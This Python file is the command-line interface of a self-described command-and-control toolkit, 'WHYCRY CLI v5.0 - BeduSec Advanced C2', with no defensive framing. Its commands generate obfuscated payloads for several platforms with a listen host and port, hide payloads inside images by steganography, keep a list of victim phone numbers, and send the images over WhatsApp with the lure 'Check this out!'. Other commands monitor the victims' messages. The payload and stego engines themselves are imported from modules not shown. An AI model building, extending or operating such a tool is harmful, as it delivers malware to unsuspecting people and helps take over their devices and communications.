#!/usr/bin/env python3
# WHYCRY CLI Interface
# Advanced Command Line Control

import asyncio
import sys
import os
import argparse
from colorama import init, Fore, Style
import json
from datetime import datetime

init(autoreset=True)

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.whatsapp_c2 import EnhancedWhatsAppC2
from core.advanced_stego import QuantumSteganography
from core.payload_factory import PayloadFactory

class WHYCRYCLI:
    """Advanced CLI Interface for WHYCRY"""
    
    def __init__(self):
        self.whatsapp = None
        self.stego = QuantumSteganography()
        self.factory = PayloadFactory()
        self.current_target = None
        self.running = True
        
        self.commands = {
            'help': self.cmd_help,
            'exit': self.cmd_exit,
            'clear': self.cmd_clear,
            'status': self.cmd_status,
            'whatsapp': self.cmd_whatsapp,
            'payload': self.cmd_payload,
            'stego': self.cmd_stego,
            'target': self.cmd_target,
            'campaign': self.cmd_campaign,
            'send': self.cmd_send,
            'monitor': self.cmd_monitor,
            'sessions': self.cmd_sessions,
            'system': self.cmd_system,
            'config': self.cmd_config
        }
        
    def print_banner(self):
        banner = f"""
{Fore.CYAN}╔═══════════════════════════════════════════════════════════╗
║  WHYCRY CLI v5.0 - BeduSec Advanced C2                    ║
║  Type 'help' for available commands                       ║
╚═══════════════════════════════════════════════════════════╝{Style.RESET_ALL}
        """
        print(banner)
    
    async def run(self):
        """Main CLI loop"""
        self.print_banner()
        
        while self.running:
            try:
                # Get command
                prompt = f"{Fore.GREEN}WHYCRY>{Style.RESET_ALL} "
                if self.current_target:
                    prompt = f"{Fore.RED}WHYCRY[{self.current_target}]>{Style.RESET_ALL} "
                
                cmd_input = input(prompt).strip()
                
                if not cmd_input:
                    continue
                
                # Parse command
                parts = cmd_input.split()
                cmd = parts[0].lower()
                args = parts[1:] if len(parts) > 1 else []
                
                # Execute command
                if cmd in self.commands:
                    await self.commands[cmd](args)
                else:
                    print(f"{Fore.RED}[-] Unknown command: {cmd}{Style.RESET_ALL}")
                    print(f"{Fore.YELLOW}[*] Type 'help' for available commands{Style.RESET_ALL}")
                    
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Press Ctrl+C again to exit or type 'exit'{Style.RESET_ALL}")
                try:
                    await asyncio.sleep(1)
                except KeyboardInterrupt:
                    await self.cmd_exit([])
            except Exception as e:
                print(f"{Fore.RED}[-] Error: {e}{Style.RESET_ALL}")
    
    async def cmd_help(self, args):
        """Show help"""
        help_text = f"""
{Fore.CYAN}WHYCRY CLI Commands:{Style.RESET_ALL}

{Fore.YELLOW}General:{Style.RESET_ALL}
  help                    - Show this help message
  exit                    - Exit WHYCRY
  clear                   - Clear screen
  status                  - Show system status
  
{Fore.YELLOW}WhatsApp Control:{Style.RESET_ALL}
  whatsapp auth           - Authenticate with WhatsApp
  whatsapp status         - Check WhatsApp connection
  whatsapp logout         - Logout from WhatsApp
  whatsapp contacts       - List contacts
  
{Fore.YELLOW}Payload Operations:{Style.RESET_ALL}
  payload gen <platform>  - Generate payload for platform
  payload list            - List generated payloads
  payload info <id>       - Show payload info
  
{Fore.YELLOW}Steganography:{Style.RESET_ALL}
  stego embed <img> <pl>  - Embed payload in image
  stego extract <img>     - Extract payload from image
  stego analyze <img>     - Analyze image for stego
  
{Fore.YELLOW}Target Management:{Style.RESET_ALL}
  target add <phone>      - Add target
  target list             - List targets
  target select <id>      - Select target
  target remove <id>      - Remove target
  
{Fore.YELLOW}Campaign Operations:{Style.RESET_ALL}
  campaign create         - Create new campaign
  campaign list           - List campaigns
  campaign launch <id>    - Launch campaign
  campaign status <id>    - Check campaign status
  
{Fore.YELLOW}Communication:{Style.RESET_ALL}
  send <msg>              - Send message to selected target
  send image <path>       - Send image to selected target
  monitor start           - Start message monitoring
  monitor stop            - Stop monitoring
  
{Fore.YELLOW}System:{Style.RESET_ALL}
  sessions                - List active sessions
  system stats            - Show system statistics
  config show             - Show configuration
  config set <key> <val>  - Set configuration value
  
{Fore.CYAN}Examples:{Style.RESET_ALL}
  whatsapp auth
  payload gen windows
  stego embed cat.jpg payload.bin
  target add +1234567890
  send "Hello from WHYCRY"
        """
        print(help_text)
    
    async def cmd_exit(self, args):
        """Exit WHYCRY"""
        confirm = input(f"{Fore.YELLOW}[?] Are you sure you want to exit? (y/n): {Style.RESET_ALL}").lower()
        if confirm == 'y':
            if self.whatsapp:
                self.whatsapp.close()
            print(f"{Fore.GREEN}[+] Goodbye!{Style.RESET_ALL}")
            self.running = False
            sys.exit(0)
    
    async def cmd_clear(self, args):
        """Clear screen"""
        os.system('cls' if os.name == 'nt' else 'clear')
        self.print_banner()
    
    async def cmd_status(self, args):
        """Show system status"""
        status = {
            'WhatsApp': 'Authenticated' if self.whatsapp and self.whatsapp.authenticated else 'Not authenticated',
            'Current Target': self.current_target or 'None',
            'Stego Engine': 'Ready',
            'Payload Factory': 'Ready',
            'Python Version': sys.version.split()[0],
            'Platform': sys.platform
        }
        
        print(f"\n{Fore.CYAN}System Status:{Style.RESET_ALL}")
        for key, value in status.items():
            print(f"  {Fore.YELLOW}{key}:{Style.RESET_ALL} {value}")
        print()
    
    async def cmd_whatsapp(self, args):
        """WhatsApp control commands"""
        if not args:
            print(f"{Fore.RED}[-] Usage: whatsapp <auth|status|logout|contacts>{Style.RESET_ALL}")
            return
        
        subcmd = args[0].lower()
        
        if subcmd == 'auth':
            if not self.whatsapp:
                self.whatsapp = EnhancedWhatsAppC2()
                self.whatsapp.create_stealth_driver()
            
            print(f"{Fore.YELLOW}[*] Starting WhatsApp authentication...{Style.RESET_ALL}")
            success = await self.whatsapp.authenticate()
            if success:
                print(f"{Fore.GREEN}[+] WhatsApp authenticated successfully!{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[-] WhatsApp authentication failed{Style.RESET_ALL}")
        
        elif subcmd == 'status':
            if self.whatsapp and self.whatsapp.authenticated:
                print(f"{Fore.GREEN}[+] WhatsApp: Authenticated{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[-] WhatsApp: Not authenticated{Style.RESET_ALL}")
        
        elif subcmd == 'logout':
            if self.whatsapp:
                self.whatsapp.close()
                self.whatsapp = None
                print(f"{Fore.GREEN}[+] WhatsApp logged out{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[*] No active WhatsApp session{Style.RESET_ALL}")
        
        elif subcmd == 'contacts':
            print(f"{Fore.YELLOW}[*] Feature not implemented in CLI{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[*] Use web interface for contact management{Style.RESET_ALL}")
        
        else:
            print(f"{Fore.RED}[-] Unknown subcommand: {subcmd}{Style.RESET_ALL}")
    
    async def cmd_payload(self, args):
        """Payload generation commands"""
        if not args:
            print(f"{Fore.RED}[-] Usage: payload <gen|list|info>{Style.RESET_ALL}")
            return
        
        subcmd = args[0].lower()
        
        if subcmd == 'gen':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: payload gen <platform>{Style.RESET_ALL}")
                print(f"{Fore.YELLOW}[*] Platforms: windows, linux, android, macos, ios{Style.RESET_ALL}")
                return
            
            platform = args[1]
            lhost = input(f"{Fore.YELLOW}[?] Listen host (default: 127.0.0.1): {Style.RESET_ALL}") or "127.0.0.1"
            lport = input(f"{Fore.YELLOW}[?] Listen port (default: 4444): {Style.RESET_ALL}") or "4444"
            
            try:
                print(f"{Fore.YELLOW}[*] Generating {platform} payload...{Style.RESET_ALL}")
                payload = self.factory.generate_payload(
                    platform_type=platform,
                    lhost=lhost,
                    lport=int(lport),
                    obfuscate=True
                )
                
                # Save payload
                timestamp = int(datetime.now().timestamp())
                filename = f"payload_{platform}_{timestamp}.bin"
                with open(filename, 'wb') as f:
                    if isinstance(payload, str):
                        f.write(payload.encode())
                    else:
                        f.write(payload)
                
                print(f"{Fore.GREEN}[+] Payload generated: {filename}{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] Size: {os.path.getsize(filename)} bytes{Style.RESET_ALL}")
                
            except Exception as e:
                print(f"{Fore.RED}[-] Failed to generate payload: {e}{Style.RESET_ALL}")
        
        elif subcmd == 'list':
            payloads = [f for f in os.listdir('.') if f.startswith('payload_')]
            if not payloads:
                print(f"{Fore.YELLOW}[*] No payloads found{Style.RESET_ALL}")
                return
            
            print(f"\n{Fore.CYAN}Generated Payloads:{Style.RESET_ALL}")
            for i, payload in enumerate(payloads, 1):
                size = os.path.getsize(payload)
                print(f"  {i}. {payload} ({size} bytes)")
            print()
        
        elif subcmd == 'info':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: payload info <filename>{Style.RESET_ALL}")
                return
            
            filename = args[1]
            if not os.path.exists(filename):
                print(f"{Fore.RED}[-] File not found: {filename}{Style.RESET_ALL}")
                return
            
            size = os.path.getsize(filename)
            created = datetime.fromtimestamp(os.path.getctime(filename))
            
            print(f"\n{Fore.CYAN}Payload Info:{Style.RESET_ALL}")
            print(f"  {Fore.YELLOW}Filename:{Style.RESET_ALL} {filename}")
            print(f"  {Fore.YELLOW}Size:{Style.RESET_ALL} {size} bytes")
            print(f"  {Fore.YELLOW}Created:{Style.RESET_ALL} {created}")
            print()
        
        else:
            print(f"{Fore.RED}[-] Unknown subcommand: {subcmd}{Style.RESET_ALL}")
    
    async def cmd_stego(self, args):
        """Steganography commands"""
        if not args:
            print(f"{Fore.RED}[-] Usage: stego <embed|extract|analyze>{Style.RESET_ALL}")
            return
        
        subcmd = args[0].lower()
        
        if subcmd == 'embed':
            if len(args) < 3:
                print(f"{Fore.RED}[-] Usage: stego embed <image> <payload>{Style.RESET_ALL}")
                return
            
            image_path = args[1]
            payload_path = args[2]
            
            if not os.path.exists(image_path):
                print(f"{Fore.RED}[-] Image not found: {image_path}{Style.RESET_ALL}")
                return
            
            if not os.path.exists(payload_path):
                print(f"{Fore.RED}[-] Payload not found: {payload_path}{Style.RESET_ALL}")
                return
            
            try:
                with open(payload_path, 'rb') as f:
                    payload_data = f.read()
                
                print(f"{Fore.YELLOW}[*] Embedding payload in image...{Style.RESET_ALL}")
                output_path, metadata = self.stego.embed_payload(image_path, payload_data)
                
                print(f"{Fore.GREEN}[+] Stego image created: {output_path}{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] Original size: {metadata['original_size']} bytes{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] Embedded size: {metadata['embedded_size']} bytes{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] Capacity used: {metadata['capacity_used']}{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] Entropy: {metadata['entropy']:.2f}{Style.RESET_ALL}")
                
            except Exception as e:
                print(f"{Fore.RED}[-] Failed to embed payload: {e}{Style.RESET_ALL}")
        
        elif subcmd == 'extract':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: stego extract <stego_image>{Style.RESET_ALL}")
                return
            
            stego_path = args[1]
            if not os.path.exists(stego_path):
                print(f"{Fore.RED}[-] Stego image not found: {stego_path}{Style.RESET_ALL}")
                return
            
            key = input(f"{Fore.YELLOW}[?] Decryption key (optional): {Style.RESET_ALL}") or None
            
            try:
                print(f"{Fore.YELLOW}[*] Extracting payload...{Style.RESET_ALL}")
                payload = self.stego.extract_payload(stego_path, key)
                
                timestamp = int(datetime.now().timestamp())
                output_file = f"extracted_payload_{timestamp}.bin"
                
                with open(output_file, 'wb') as f:
                    f.write(payload)
                
                print(f"{Fore.GREEN}[+] Payload extracted: {output_file}{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] Size: {len(payload)} bytes{Style.RESET_ALL}")
                
            except Exception as e:
                print(f"{Fore.RED}[-] Failed to extract payload: {e}{Style.RESET_ALL}")
        
        elif subcmd == 'analyze':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: stego analyze <image>{Style.RESET_ALL}")
                return
            
            image_path = args[1]
            if not os.path.exists(image_path):
                print(f"{Fore.RED}[-] Image not found: {image_path}{Style.RESET_ALL}")
                return
            
            try:
                print(f"{Fore.YELLOW}[*] Analyzing image for steganography...{Style.RESET_ALL}")
                analysis = self.stego.analyze(image_path)
                
                print(f"\n{Fore.CYAN}Steganalysis Results:{Style.RESET_ALL}")
                for key, value in analysis.items():
                    print(f"  {Fore.YELLOW}{key}:{Style.RESET_ALL} {value}")
                print()
                
            except Exception as e:
                print(f"{Fore.RED}[-] Failed to analyze image: {e}{Style.RESET_ALL}")
        
        else:
            print(f"{Fore.RED}[-] Unknown subcommand: {subcmd}{Style.RESET_ALL}")
    
    async def cmd_target(self, args):
        """Target management commands"""
        if not args:
            print(f"{Fore.RED}[-] Usage: target <add|list|select|remove>{Style.RESET_ALL}")
            return
        
        subcmd = args[0].lower()
        
        if subcmd == 'add':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: target add <phone_number>{Style.RESET_ALL}")
                return
            
            phone = args[1]
            name = input(f"{Fore.YELLOW}[?] Target name (optional): {Style.RESET_ALL}") or "Unknown"
            
            # Save to targets file
            targets = self._load_targets()
            targets[phone] = {
                'phone': phone,
                'name': name,
                'added': datetime.now().isoformat(),
                'status': 'pending'
            }
            
            self._save_targets(targets)
            print(f"{Fore.GREEN}[+] Target added: {phone} ({name}){Style.RESET_ALL}")
        
        elif subcmd == 'list':
            targets = self._load_targets()
            if not targets:
                print(f"{Fore.YELLOW}[*] No targets configured{Style.RESET_ALL}")
                return
            
            print(f"\n{Fore.CYAN}Targets:{Style.RESET_ALL}")
            for i, (phone, info) in enumerate(targets.items(), 1):
                status_color = Fore.GREEN if info.get('status') == 'active' else Fore.YELLOW
                print(f"  {i}. {phone} - {info.get('name')} [{status_color}{info.get('status')}{Style.RESET_ALL}]")
            print()
        
        elif subcmd == 'select':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: target select <phone_number>{Style.RESET_ALL}")
                return
            
            phone = args[1]
            targets = self._load_targets()
            
            if phone in targets:
                self.current_target = phone
                print(f"{Fore.GREEN}[+] Target selected: {phone}{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[-] Target not found: {phone}{Style.RESET_ALL}")
        
        elif subcmd == 'remove':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: target remove <phone_number>{Style.RESET_ALL}")
                return
            
            phone = args[1]
            targets = self._load_targets()
            
            if phone in targets:
                del targets[phone]
                self._save_targets(targets)
                
                if self.current_target == phone:
                    self.current_target = None
                
                print(f"{Fore.GREEN}[+] Target removed: {phone}{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[-] Target not found: {phone}{Style.RESET_ALL}")
        
        else:
            print(f"{Fore.RED}[-] Unknown subcommand: {subcmd}{Style.RESET_ALL}")
    
    async def cmd_campaign(self, args):
        """Campaign management commands"""
        print(f"{Fore.YELLOW}[*] Campaign management requires web interface{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Use: python run.py --mode web{Style.RESET_ALL}")
    
    async def cmd_send(self, args):
        """Send message or image"""
        if not self.current_target:
            print(f"{Fore.RED}[-] No target selected. Use 'target select <phone>' first{Style.RESET_ALL}")
            return
        
        if not self.whatsapp or not self.whatsapp.authenticated:
            print(f"{Fore.RED}[-] WhatsApp not authenticated. Use 'whatsapp auth' first{Style.RESET_ALL}")
            return
        
        if not args:
            print(f"{Fore.RED}[-] Usage: send <message> OR send image <path>{Style.RESET_ALL}")
            return
        
        if args[0].lower() == 'image':
            if len(args) < 2:
                print(f"{Fore.RED}[-] Usage: send image <path>{Style.RESET_ALL}")
                return
            
            image_path = args[1]
            if not os.path.exists(image_path):
                print(f"{Fore.RED}[-] Image not found: {image_path}{Style.RESET_ALL}")
                return
            
            try:
                print(f"{Fore.YELLOW}[*] Sending image to {self.current_target}...{Style.RESET_ALL}")
                success = await self.whatsapp.send_message(
                    self.current_target,
                    "Check this out!",
                    is_image=True,
                    image_path=image_path
                )
                
                if success:
                    print(f"{Fore.GREEN}[+] Image sent successfully!{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[-] Failed to send image{Style.RESET_ALL}")
                    
            except Exception as e:
                print(f"{Fore.RED}[-] Error: {e}{Style.RESET_ALL}")
        
        else:
            message = ' '.join(args)
            
            try:
                print(f"{Fore.YELLOW}[*] Sending message to {self.current_target}...{Style.RESET_ALL}")
                success = await self.whatsapp.send_message(
                    self.current_target,
                    message,
                    is_image=False
                )
                
                if success:
                    print(f"{Fore.GREEN}[+] Message sent successfully!{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[-] Failed to send message{Style.RESET_ALL}")
                    
            except Exception as e:
                print(f"{Fore.RED}[-] Error: {e}{Style.RESET_ALL}")
    
    async def cmd_monitor(self, args):
        """Monitor incoming messages"""
        if not args:
            print(f"{Fore.RED}[-] Usage: monitor <start|stop>{Style.RESET_ALL}")
            return
        
        subcmd = args[0].lower()
        
        if subcmd == 'start':
            if not self.whatsapp or not self.whatsapp.authenticated:
                print(f"{Fore.RED}[-] WhatsApp not authenticated{Style.RESET_ALL}")
                return
            
            print(f"{Fore.YELLOW}[*] Starting message monitoring...{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop{Style.RESET_ALL}")
            
            async def message_callback(message):
                sender = message.get('sender', 'Unknown')
                text = message.get('text', '')
                timestamp = message.get('timestamp', time.time())
                
                time_str = datetime.fromtimestamp(timestamp).strftime('%H:%M:%S')
                print(f"\n{Fore.CYAN}[{time_str}] {sender}:{Style.RESET_ALL} {text}")
                print(f"{Fore.GREEN}WHYCRY>{Style.RESET_ALL} ", end='', flush=True)
            
            try:
                await self.whatsapp.monitor_messages(message_callback)
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[*] Monitoring stopped{Style.RESET_ALL}")
            except Exception as e:
                print(f"\n{Fore.RED}[-] Monitoring error: {e}{Style.RESET_ALL}")
        
        elif subcmd == 'stop':
            print(f"{Fore.YELLOW}[*] Monitoring can only be stopped with Ctrl+C{Style.RESET_ALL}")
        
        else:
            print(f"{Fore.RED}[-] Unknown subcommand: {subcmd}{Style.RESET_ALL}")
    
    async def cmd_sessions(self, args):
        """List active sessions"""
        print(f"{Fore.YELLOW}[*] Session management requires web interface{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Use: python run.py --mode web{Style.RESET_ALL}")
    
    async def cmd_system(self, args):
        """System commands"""
        if not args:
            print(f"{Fore.RED}[-] Usage: system <stats>{Style.RESET_ALL}")
            return
        
        subcmd = args[0].lower()
        
        if subcmd == 'stats':
            import psutil
            
            cpu = psutil.cpu_percent()
            memory = psutil.virtual_memory().percent
            disk = psutil.disk_usage('/').percent
            threads = psutil.Process().num_threads()
            
            print(f"\n{Fore.CYAN}System Statistics:{Style.RESET_ALL}")
            print(f"  {Fore.YELLOW}CPU Usage:{Style.RESET_ALL} {cpu}%")
            print(f"  {Fore.YELLOW}Memory Usage:{Style.RESET_ALL} {memory}%")
            print(f"  {Fore.YELLOW}Disk Usage:{Style.RESET_ALL} {disk}%")
            print(f"  {Fore.YELLOW}Threads:{Style.RESET_ALL} {threads}")
            print(f"  {Fore.YELLOW}Python Version:{Style.RESET_ALL} {sys.version.split()[0]}")
            print(f"  {Fore.YELLOW}Platform:{Style.RESET_ALL} {sys.platform}")
            print()
        
        else:
            print(f"{Fore.RED}[-] Unknown subcommand: {subcmd}{Style.RESET_ALL}")
    
    async def cmd_config(self, args):
        """Configuration commands"""
        print(f"{Fore.YELLOW}[*] Configuration management requires web interface{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Use: python run.py --mode web{Style.RESET_ALL}")
    
    def _load_targets(self):
        """Load targets from file"""
        targets_file = 'storage/targets.json'
        if os.path.exists(targets_file):
            try:
                with open(targets_file, 'r') as f:
                    return json.load(f)
            except:
                return {}
        return {}
    
    def _save_targets(self, targets):
        """Save targets to file"""
        targets_file = 'storage/targets.json'
        os.makedirs('storage', exist_ok=True)
        with open(targets_file, 'w') as f:
            json.dump(targets, f, indent=2)

if __name__ == "__main__":
    cli = WHYCRYCLI()
    asyncio.run(cli.run())
